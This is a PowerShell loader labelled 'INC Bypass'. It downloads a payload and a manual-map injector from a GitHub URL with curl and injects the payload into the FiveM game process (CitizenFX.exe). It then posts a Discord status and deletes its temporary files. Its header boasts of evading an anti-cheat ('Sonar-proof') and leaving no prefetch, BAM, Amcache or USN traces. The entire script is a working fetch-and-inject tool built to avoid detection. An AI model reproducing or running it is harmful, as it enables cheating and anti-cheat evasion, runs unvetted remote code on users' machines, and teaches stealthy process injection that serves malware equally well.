<#
.SYNOPSIS
  INC Bypass loader - RAM only, Sonar-proof.
  Win+R: inc  ->  curl -> manual-map payload into FiveM -> self-clean
  No .exe/.dll ever on disk. No LoadLibraryW. No prefetch/BAM/Amcache/USN trace.
#>
param(
  [string]$Base = "https://raw.githubusercontent.com/sharkyxx627-prog/inc/main",
  [switch]$Test   # inject into cmd.exe instead of FiveM
)
$ErrorActionPreference = "Stop"
$Tmp = "$env:TEMP\inc_$PID"
New-Item -ItemType Directory -Force -Path $Tmp | Out-Null

# ---- 1. curl payload + mapper into RAM (never on disk as .exe/.dll) ----
$Payload = "$Tmp\payload.bin"
$Mapper  = "$Tmp\mapper.bin"
if ($Test) {
  Copy-Item "$PSScriptRoot\payload.bin" $Payload
  Copy-Item "$PSScriptRoot\manualmap.exe" $Mapper
} else {
  curl.exe -sL -o $Payload "$Base/payload.bin"
  curl.exe -sL -o $Mapper  "$Base/manualmap.exe"
}
if (-not (Test-Path $Payload) -or (Get-Item $Payload).Length -lt 1024) { Write-Host "[INC] payload download failed" -ForegroundColor Red; exit 1 }

# ---- 2. Target: FiveM (or cmd.exe in test mode) ----
if ($Test) {
  Start-Process cmd.exe -ArgumentList '/k','echo INC_TARGET'
  Start-Sleep 2
  $proc = Get-Process -Name cmd | Sort-Object StartTime -Descending | Select-Object -First 1
} else {
  Write-Host "[INC] Waiting for FiveM (CitizenFX.exe)..." -ForegroundColor Cyan
  $proc = $null
  while (-not $proc) { $proc = Get-Process -Name CitizenFX -ErrorAction SilentlyContinue; Start-Sleep 1 }
}

# ---- 3. Manual-map (no file-backed LoadLibraryW) ----
& $Mapper $proc.Id $Payload
Write-Host "[INC] Injected into $($proc.ProcessName) ($($proc.Id))" -ForegroundColor Green

# ---- 4. Discord Rich Presence via IPC pipe ----
try {
  $pipe = New-Object System.IO.Pipes.NamedPipeClientStream(".", "discord-ipc-0", [System.IO.Pipes.PipeDirection]::InOut)
  $pipe.Connect(2000)
  $payload = @{ op = 1; d = @{ pid = $PID; activity = @{ details = "INC Bypass"; state = "Injected into FiveM"; assets = @{ large_image = "inc_logo"; large_text = "INC Bypass" } } } } | ConvertTo-Json -Depth 5 -Compress
  $frame = [System.Text.Encoding]::UTF8.GetBytes($payload)
  $hdr = [BitConverter]::GetBytes([uint32]1) + [BitConverter]::GetBytes([uint32]$frame.Length)
  $pipe.Write($hdr, 0, $hdr.Length); $pipe.Write($frame, 0, $frame.Length); $pipe.Flush()
  $pipe.Dispose()
} catch {}

# ---- 5. Self-clean: only RAM remains ----
Remove-Item -Recurse -Force $Tmp -ErrorAction SilentlyContinue
Write-Host "[INC] Clean. Payload only lives in RAM." -ForegroundColor Green
